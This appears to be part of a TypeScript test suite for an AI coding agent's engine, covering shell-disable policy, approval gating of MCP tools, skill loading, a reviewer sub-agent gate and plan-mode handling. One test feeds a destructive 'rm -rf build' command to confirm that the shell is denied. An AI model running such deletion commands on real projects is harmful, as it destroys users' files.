      out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
        messages: [{ role: 'user', content: 'edit foo.txt' }],
        mode: 'agent',
        autoApprove: true,
        lintFixRounds: 1,
      })));
    } finally {
      g.__tiermuxTestConfig = prev;
    }
    ok('28h. the verdict is re-run after a later fix pass edited the tree',
      out.verifyOutcome === 'failed', `verifyOutcome=${out.verifyOutcome} lint=${out.lintOutcome}`);
    ok('28h. the report does NOT claim verified for a tree the check fails',
      out.workReport?.verifyOutcome !== 'verified', String(out.workReport?.verifyOutcome));
  }

  // ── Scenario 29: `commandApproval: "never"` DISABLES the shell ───────────────
  // package.json says "Disable terminal command execution entirely"; policyFromSettings used to
  // fold it into full-auto, so the setting that switches the shell OFF auto-approved every
  // command with no prompt. Found 2026-09-05 while wiring the verify gate.
  {
    const off = { ...prodDefaultPolicy, mode: 'full-auto' as const, shellDisabled: true };
    const v = await resolvePolicy({ toolName: 'runCommand', input: { command: 'rm -rf build' } }, off);
    ok('29. shell is DENIED under commandApproval "never", even in full-auto',
      (v as { type: string }).type === 'denied', JSON.stringify(v));
    const stillEdits = await resolvePolicy({ toolName: 'editFile', input: { path: 'a.ts' } }, off);
    ok('29. and only the SHELL is disabled — file tools are unaffected',
      (stillEdits as { type: string }).type === 'approved', JSON.stringify(stillEdits));
    const onPolicy = policyFromSettings(false, 'agent', 's29');
    ok('29. policyFromSettings leaves the shell enabled by default', onPolicy.shellDisabled === false,
      String(onPolicy.shellDisabled));
  }

  // ── Scenario 30: MCP server tools actually reach the model ──────────────────
  // `createMcpTools` shipped with NO caller for the whole v3 era: servers connected,
  // "Reconnect MCP Servers" worked, `tiermux.mcpServers` was documented — and buildV3ToolSet
  // had no MCP branch, so the model was never shown one of their tools. Found by a
  // reachability sweep, 2026-09-05.
  {
    const fakeMcp = {
      listToolSpecs: () => ([{
        type: 'function' as const,
        function: {
          name: 'mcp__docs__search',
          description: '[MCP:docs] Search the docs',
          parameters: { type: 'object', properties: { q: { type: 'string' } } },
        },
      }]),
      callTool: async (name: string, argsJson: string) => `called ${name} with ${argsJson}`,
      isMcpTool: (n: string) => n === 'mcp__docs__search',
    };
    setMcpManager(fakeMcp as never);
    try {
      const agentTools = Object.keys(buildV3ToolSet('agent'));
      ok('30. an MCP tool is offered in agent mode', agentTools.includes('mcp__docs__search'), agentTools.join(','));
      ok('30. the built-ins are still all there', agentTools.includes('readFile') && agentTools.includes('editFile'));

      // The two read-only modes deliberately do NOT get them: an MCP tool's capability is
      // unknowable, plan mode's policy would deny it anyway, and ask mode would AUTO-APPROVE
      // it under full-auto — quietly breaking the read-only promise.
      ok('30. plan mode does not offer MCP tools', !Object.keys(buildV3ToolSet('plan')).includes('mcp__docs__search'));
      ok('30. ask mode does not offer MCP tools', !Object.keys(buildV3ToolSet('ask')).includes('mcp__docs__search'));

      // Not read-only ⇒ the normal approval chain asks first. Right default for a tool whose
      // code lives outside this repo.
      const verdict = await resolvePolicy({ toolName: 'mcp__docs__search' },
        { ...prodDefaultPolicy, mode: 'ask' as const },
        async () => 'allow');
      ok('30. an MCP tool is gated by approval, not auto-run',
        (verdict as { type: string }).type === 'approved', JSON.stringify(verdict));
      const denied = await resolvePolicy({ toolName: 'mcp__docs__search' },
        { ...prodDefaultPolicy, mode: 'ask' as const }, async () => 'deny');
      ok('30. and a refusal blocks it', (denied as { type: string }).type === 'denied', JSON.stringify(denied));
    } finally {
      setMcpManager(undefined as never);
    }
    ok('30. no MCP manager ⇒ no MCP tools, no crash',
      !Object.keys(buildV3ToolSet('agent')).some((k) => k.startsWith('mcp__')));
  }

  // ── Scenario 31: the model loads an installed skill on its own ──────────────
  // Global skills only reached the model when the user typed `/name`; Claude Code lets the model
  // pick one from the listing. The body must arrive only when called, never in the offer.
  {
    const skills = [{ name: 'deploy', description: 'Ship the app to prod', prompt: 'SECRET-DEPLOY-STEPS', dir: '/tmp/skills/deploy' }];
    const offered = buildV3ToolSet('ask', { skills });
    const desc = String((offered.skill as { description?: string } | undefined)?.description ?? '');
    ok('31. skill tool offered when skills exist, with name + description', desc.includes('deploy: Ship the app to prod'), desc.slice(-80));
    ok('31. the listing does not carry the body', !desc.includes('SECRET-DEPLOY-STEPS'));
    ok('31. no skills ⇒ no skill tool', !('skill' in buildV3ToolSet('agent')));

    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'skill', input: { name: 'deploy' } }] },
      { text: 'done' },
    ], 's31');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'deploy it' }],
      mode: 'ask',
      skills,
    })));
    const result = out.workMessages?.filter((m) => m.role === 'tool').map((m) => String(m.content)).join('') ?? '';
    ok('31. calling it returns the skill body', result.includes('SECRET-DEPLOY-STEPS'), result.slice(0, 120));
  }

  // ── Scenario 32: the REVIEW GATE (L3) — an independent critic reads the diff ──
  // Same bounded shape as the todo audit: agent mode, multi-file turns only, one read-only
  // sub-agent, ONE fix pass on FINDINGS, best-effort (a dead reviewer never loses the turn).
  {
    const { __setSubagentModelForTests } = await import('../src/agent/core/subagent');

    // (a) FINDINGS → the turn gets one fix pass with the report, outcome recorded
    {
      const ws = makeWorkspace();
      const reviewer = createMockModel([{ text: 'foo.txt:1 — the replace dropped the trailing newline.\nVERDICT: FINDINGS' }], 's32-review');
      __setSubagentModelForTests(reviewer as never);
      const m = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'done' } }] },
        { toolCalls: [{ toolName: 'editFile', input: { path: 'bar.txt', search: 'second', replace: 'changed' } }] },
        { text: 'finished' },
        { text: 'fixed what the review found' },
      ], 's32-a');
      const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
        messages: [{ role: 'user', content: 'change two files' }],
        mode: 'agent', autoApprove: true, reviewGate: true,
      })));
      __setSubagentModelForTests(undefined);
      const sawTask = JSON.stringify(reviewer.calls[0]?.messages ?? []);
      ok('32. the reviewer was asked about the changed files', sawTask.includes('foo.txt') && sawTask.includes('bar.txt'), sawTask.slice(0, 160));
      ok('32. findings are reported', out.reviewOutcome === 'findings', String(out.reviewOutcome));
      ok('32. and the turn got ONE fix pass with the report',
        JSON.stringify(m.calls[m.calls.length - 1]?.messages ?? []).includes('found defects'), `calls=${m.calls.length}`);
      ok('32. the work still ships', out.text.length > 0 && ws.read('foo.txt') === 'done world', ws.read('foo.txt'));
      ok('32. the work report carries the verdict', out.workReport?.reviewOutcome === 'findings', String(out.workReport?.reviewOutcome));
    }

    // (b) CLEAN → no extra pass, outcome recorded
    {
      const ws = makeWorkspace();
      const reviewer = createMockModel([{ text: 'Both edits look right.\nVERDICT: CLEAN' }], 's32-clean');
      __setSubagentModelForTests(reviewer as never);
      const m = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'done' } }] },
        { toolCalls: [{ toolName: 'editFile', input: { path: 'bar.txt', search: 'second', replace: 'changed' } }] },
        { text: 'finished' },
      ], 's32-b');
      const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
        messages: [{ role: 'user', content: 'change two files' }],
        mode: 'agent', autoApprove: true, reviewGate: true,
      })));
      __setSubagentModelForTests(undefined);
      ok('32. a clean review adds no pass', out.reviewOutcome === 'clean' && m.calls.length === 3, `${out.reviewOutcome} calls=${m.calls.length}`);
    }

    // (c) gate off, single-file turn, or a dead reviewer → never fires / never loses the turn
    {
      const ws = makeWorkspace();
      const reviewer = createMockModel([{ text: 'VERDICT: CLEAN' }], 's32-off');
      __setSubagentModelForTests(reviewer as never);

      // reviewGate:false with two changed files → reviewer never called
      const m1 = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'done' } }] },
        { toolCalls: [{ toolName: 'editFile', input: { path: 'bar.txt', search: 'second', replace: 'changed' } }] },
        { text: 'finished' },
      ], 's32-c1');
      const out1 = await runWithWorkspaceRoot(ws.root, () => engineTurn(m1, engineOpts({
        messages: [{ role: 'user', content: 'change two files' }],
        mode: 'agent', autoApprove: true, reviewGate: false,
      })));
      ok('32. reviewGate:false disables it', reviewer.calls.length === 0 && out1.reviewOutcome === undefined);

      // ONE file touched by TWO tools → changedFilesFrom yields two entries but the path
      // count is one — below the threshold, reviewer never called (regression: tool+path
      // dedup used to let writeFile+editFile on one file fake a multi-file turn)
      const ws2 = makeWorkspace();
      const m2 = createMockModel([
        { toolCalls: [{ toolName: 'writeFile', input: { path: 'foo.txt', content: 'rewritten' } }] },
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'rewritten', replace: 'final' } }] },
        { text: 'finished' },
      ], 's32-c2');
      const out2 = await runWithWorkspaceRoot(ws2.root, () => engineTurn(m2, engineOpts({
        messages: [{ role: 'user', content: 'change one file twice' }],
        mode: 'agent', autoApprove: true, reviewGate: true,
      })));
      ok('32. one file via two tools never reaches the reviewer', reviewer.calls.length === 0 && out2.reviewOutcome === undefined);

      // a verdict-free report → gate skips quietly, turn unaffected
      const ws2b = makeWorkspace();
      const muteReviewer = createMockModel([{ text: 'I could not run git diff — no verdict.' }], 's32-mute');
      __setSubagentModelForTests(muteReviewer as never);
      const m2b = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'done' } }] },
        { toolCalls: [{ toolName: 'editFile', input: { path: 'bar.txt', search: 'second', replace: 'changed' } }] },
        { text: 'finished' },
      ], 's32-c2b');
      const out2b = await runWithWorkspaceRoot(ws2b.root, () => engineTurn(m2b, engineOpts({
        messages: [{ role: 'user', content: 'change two files' }],
        mode: 'agent', autoApprove: true, reviewGate: true,
      })));
      __setSubagentModelForTests(reviewer as never);
      ok('32. no verdict skips the gate quietly', muteReviewer.calls.length === 1 && out2b.reviewOutcome === undefined && out2b.text.length > 0);

      // reviewer throws → the turn still ships
      const deadReviewer = { doStream: () => { throw new Error('provider down'); } };
      __setSubagentModelForTests(deadReviewer as never);
      const ws3 = makeWorkspace();
      const m3 = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'done' } }] },
        { toolCalls: [{ toolName: 'editFile', input: { path: 'bar.txt', search: 'second', replace: 'changed' } }] },
        { text: 'finished' },
      ], 's32-c3');
      const out3 = await runWithWorkspaceRoot(ws3.root, () => engineTurn(m3, engineOpts({
        messages: [{ role: 'user', content: 'change two files' }],
        mode: 'agent', autoApprove: true, reviewGate: true,
      })));
      __setSubagentModelForTests(undefined);
      ok('32. a dead reviewer never loses the turn', out3.text.length > 0 && out3.reviewOutcome === undefined, String(out3.reviewOutcome));
    }
  }

  // ── Scenario 33: the plan-gap nudge survives a multi-line request ────────────
  // `looksLikeQuestion` tested /\?\s*$/m, so `$` matched at ANY line end: "Why does it fail?\nFix
  // it." was read as a question and the plan-gap continuation was suppressed, ending plan mode
  // with no plan (audit 2026-12-22). Only a message that ENDS on the question is a question.
  {
    const ws = makeWorkspace();
    const planCall: MockResponse = { toolCalls: [{ toolName: 'exitPlanMode', input: {
      outcome: 'plan', title: 'Fix the build',
      interpretation: 'the build fails because the config omits the target',
      steps: [{ what: 'Add the missing target', files: ['foo.txt'], evidence: 'config has no target line', verify: 'run the build' }],
    } }] };

    const q = createMockModel([{ text: 'It fails because the config omits the target.' }], 's33-q');
    const qOut = await runWithWorkspaceRoot(ws.root, () => engineTurn(q, engineOpts({
      messages: [{ role: 'user', content: 'Why does the build fail?' }], mode: 'plan',
    })));
    ok('33. a message that IS a question is answered, no continuation pass',
      q.calls.length === 1 && !qOut.plan, `calls=${q.calls.length}`);

    const mixed = createMockModel([{ text: 'Here is my analysis.' }, planCall], 's33-mixed');
    const mixedOut = await runWithWorkspaceRoot(ws.root, () => engineTurn(mixed, engineOpts({
      // NOT an interrogative opener (that carve-out is separate) — the only "?" is on an EARLIER
      // line, which is exactly what the multiline `$` used to match.
      messages: [{ role: 'user', content: 'Should I use the worker pattern?\nAlso add the missing validation.' }], mode: 'plan',
    })));
    ok('33. an earlier line ending in "?" does not suppress the plan-gap nudge',
      mixed.calls.length === 2 && mixedOut.plan?.title === 'Fix the build',
      `calls=${mixed.calls.length} plan=${JSON.stringify(mixedOut.plan?.title)}`);
  }

  console.log(failures === 0 ? '\nALL 33 FOUNDATION SCENARIOS PASS — gate open for steps 9-10' : `\n${failures} FAILURE(S) — FOUNDATION GATE BLOCKED, adapt the plan before deleting`);
  process.exit(failures === 0 ? 0 : 1);
}

void main();
